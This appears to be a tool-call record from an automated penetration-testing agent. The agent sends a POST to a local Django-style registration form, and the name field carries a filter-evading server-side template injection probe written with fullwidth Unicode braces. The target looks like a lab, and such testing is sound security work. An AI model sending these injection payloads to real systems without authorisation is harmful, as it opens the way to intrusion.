# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, expect 302 to step2 with sessionid Set-Cookie; if 200 then form validation failed","directly_call_identifier":"post_step1_unicode_ssti","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"csrfmiddlewaretoken=4ROFmR5N8CcuvSOvhCqCv8faBc6svfL20BHxywmWLsvBX2Z6SCcZcuNxdKCbj4w9\u0026name=%EF%BD%9B%EF%BD%9B7*7%EF%BD%9D%EF%BD%9D\u0026password=TestPassword123","content-type":"application/x-www-form-urlencoded","headers":"Cookie: csrftoken=6U32mPrjN0thCklLLaWxRwIxMIGTYZVh\nReferer: http://127.0.0.1:32831/accounts/register/step1/","method":"POST","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32831/accounts/register/step1/"}}
```

